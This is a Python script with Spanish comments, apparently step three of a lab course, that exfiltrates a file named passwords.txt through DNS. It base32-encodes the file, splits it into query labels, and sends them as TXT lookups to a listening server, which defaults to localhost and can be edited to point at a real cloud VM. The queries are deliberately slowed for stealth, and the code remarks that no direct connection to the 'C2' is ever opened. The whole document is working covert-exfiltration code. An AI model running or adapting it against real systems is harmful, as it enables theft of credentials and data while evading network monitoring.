#!/usr/bin/env python3
"""agente_dns.py — Paso 3: exfiltración por DNS

Los datos viajan fragmentados y codificados en base32 como etiquetas
de consultas DNS:  3.cgfziajlmvzhimjtfvzq....exfil.lab
Nunca hay conexión directa al "C2": solo consultas DNS.

Uso local (misma máquina):  python3 agente_dns.py
Uso real (VM en GCP):       edita SERVIDOR con la IP de la VM y PUERTO=53
"""
import socket
import struct
import base64
import time
import random

SERVIDOR = "127.0.0.1"          # ← en GCP: la IP externa de tu VM buzón
PUERTO = 5353                   # ← en la VM real: 53
DOMINIO = "exfil.lab"           # simulado; con dominio real sería tudominio.com
ARCHIVO = "passwords.txt"


def consulta(nombre):
    """Construye y envía una consulta DNS TXT a mano (paquete binario mínimo)."""
    tid = random.randint(0, 65535)
    header = struct.pack(">HHHHHH", tid, 0x0100, 1, 0, 0, 0)
    qname = b"".join(bytes([len(p)]) + p.encode() for p in nombre.split(".")) + b"\x00"
    paquete = header + qname + struct.pack(">HH", 16, 1)  # tipo TXT, clase IN
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    s.sendto(paquete, (SERVIDOR, PUERTO))
    s.close()


datos = base64.b32encode(open(ARCHIVO, "rb").read()).decode().lower().rstrip("=")
fragmentos = [datos[i:i + 50] for i in range(0, len(datos), 50)]

print(f"[*] exfiltrando {ARCHIVO} ({len(datos)} chars) en {len(fragmentos)} consultas DNS…")
for i, frag in enumerate(fragmentos):
    consulta(f"{i}.{frag}.{DOMINIO}")
    time.sleep(0.4)             # despacio: el DNS sigiloso no tiene prisa
consulta(f"fin.{len(fragmentos)}.{DOMINIO}")
print("[+] listo — y nunca abriste una conexión al buzón")
